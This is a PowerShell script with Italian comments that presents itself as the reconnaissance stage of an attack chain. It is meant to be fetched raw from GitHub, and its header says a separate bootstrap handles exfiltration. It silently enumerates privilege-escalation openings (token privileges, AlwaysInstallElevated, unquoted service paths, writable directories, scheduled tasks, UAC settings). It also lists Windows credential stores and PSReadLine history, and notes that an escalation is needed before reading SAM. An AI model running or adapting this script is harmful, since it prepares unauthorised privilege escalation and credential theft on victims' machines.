# e_stage.ps1 - WIN11 standard-user recon (solo lettura, zero rete, nessun segreto)
# Pubblicabile su GitHub: https://github.com/m4g1c4/flip0sheats -> raw main/e_stage.ps1
# Scrive il report in %TEMP%\e_report.txt e termina. L'exfil avviene nel bootstrap.

$ErrorActionPreference = 'SilentlyContinue'

$out = @()
$out += "=== WIN11 std-user recon - $(Get-Date -Format o) ==="
$out += "User: $(whoami) | Host: $env:COMPUTERNAME | Domain: $env:USERDOMAIN"
$out += "OS: " + (Get-CimInstance Win32_OperatingSystem | Select-Object Caption,Version,BuildNumber | Format-List | Out-String).Trim()

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$out += "Admin: $isAdmin"

$out += "`n[1] Privilegi rilevanti:"
$out += ((whoami /priv 2>$null | Out-String) -split "`n" | Select-String -Pattern 'SeDebug|SeBackup|SeRestore|SeTakeOwnership|SeImpersonate|SeAssignPrimary|SeLoadDriver|SeCreateToken' | ForEach-Object { "  " + $_.Line.Trim() } | Out-String).Trim()

$out += "`n[2] AlwaysInstallElevated:"
$out += "  HKLM: " + (Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer' -Name AlwaysInstallElevated -ErrorAction SilentlyContinue).AlwaysInstallElevated
$out += "  HKCU: " + (Get-ItemProperty 'HKCU:\Software\Policies\Microsoft\Windows\Installer' -Name AlwaysInstallElevated -ErrorAction SilentlyContinue).AlwaysInstallElevated

$out += "`n[3] Services (unquoted / ProgramData / Temp):"
Get-CimInstance Win32_Service |
  Where-Object { $_.PathName -match '^"?[^"]+\s' -or $_.PathName -match 'ProgramData' -or $_.PathName -match 'Temp' } |
  Select-Object Name,StartMode,State,PathName |
  Format-Table -AutoSize | Out-String | ForEach-Object { $out += $_ }

$out += "`n[4] Writable dirs:"
foreach ($d in @("$env:ProgramData","$env:TEMP","$env:LOCALAPPDATA","C:\Windows\Temp","C:\Program Files","C:\Program Files (x86)")) {
  if (-not (Test-Path $d)) { continue }
  $p = Join-Path $d ("wt_" + [guid]::NewGuid().ToString("N").Substring(0,6))
  try { [IO.File]::WriteAllText($p,"t"); Remove-Item $p -Force; $out += "  W  $d" } catch { $out += "  NO $d" }
}

$out += "`n[5] Scheduled tasks (Run As User / Task To Run):"
try {
  schtasks /query /fo LIST /v 2>$null | Select-String -Pattern 'TaskName|Run As User|Task To Run' |
    Select-Object -First 150 | ForEach-Object { $out += "  " + $_.Line.Trim() }
} catch {}

$out += "`n[6] UAC:"
$out += "  EnableLUA: " + (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' -Name EnableLUA -ErrorAction SilentlyContinue).EnableLUA
$out += "  ConsentPromptBehaviorAdmin: " + (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' -Name ConsentPromptBehaviorAdmin -ErrorAction SilentlyContinue).ConsentPromptBehaviorAdmin

$out += "`n[7] Own credential/token surfaces:"
foreach ($p in @("$env:APPDATA\Microsoft\Credentials","$env:LOCALAPPDATA\Microsoft\Credentials","$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine")) {
  if (Test-Path $p) { $out += "  FOUND: $p"; Get-ChildItem $p -Force -ErrorAction SilentlyContinue | Select-Object -First 20 FullName,Length | Format-Table -AutoSize | Out-String | ForEach-Object { $out += $_ } }
}

$out += "`n[8] Net:"
$out += (Get-NetIPConfiguration 2>$null | Out-String).Trim()
$out += "  Proxy: $env:HTTP_PROXY $env:HTTPS_PROXY"

$out += "`n[9] SAM read: skipped (requires Admin). Serve prima una via di escalation."

$report = ($out -join "`n")
$reportPath = Join-Path $env:TEMP 'e_report.txt'
Set-Content -Path $reportPath -Value $report -Encoding UTF8
